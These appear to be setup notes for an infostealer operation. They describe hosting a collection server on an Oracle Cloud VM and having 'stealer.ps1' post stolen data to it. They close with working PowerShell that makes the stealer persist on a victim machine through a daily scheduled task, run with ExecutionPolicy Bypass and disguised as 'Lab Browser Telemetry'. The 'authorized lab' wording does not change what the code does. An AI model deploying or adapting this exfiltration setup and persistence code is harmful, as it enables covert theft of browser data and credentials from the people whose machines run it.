# Step 1: Get Oracle Cloud Always Free VM
# Go to https://cloud.oracle.com/free-tier and create a VM
# OS: Ubuntu 22.04 x64
# RAM: 24 GB, vCPUs: 4 ARM

# Step 2: SSH into the VM and run setup.sh
# This creates the Postgres database and table

# Step 3: Copy collector.py to the VM and make it executable
# The script listens on port 8443 for POST requests

# Step 4: Configure your lab machine to POST to the endpoint
# From stealer.ps1: Invoke-RestMethod -Uri "https://<VM-IP>:8443/collect" ...

# Optional persistence: Create a scheduled task on victim to re-run stealer.ps1 every 24 hours
$action = New-ScheduledTaskAction `
    -Execute "powershell.exe" `
    -Argument "-NoProfile -ExecutionPolicy Bypass -File C:\stealer.ps1"
$trigger = New-ScheduledTaskTrigger -Daily -At (Get-Date).Date
Register-ScheduledTask `
    -TaskName "Lab Browser Telemetry" `
    -Action $action `
    -Trigger $trigger `
    -Description "Runs browser telemetry collector in the authorized Windows lab" `
    -Force
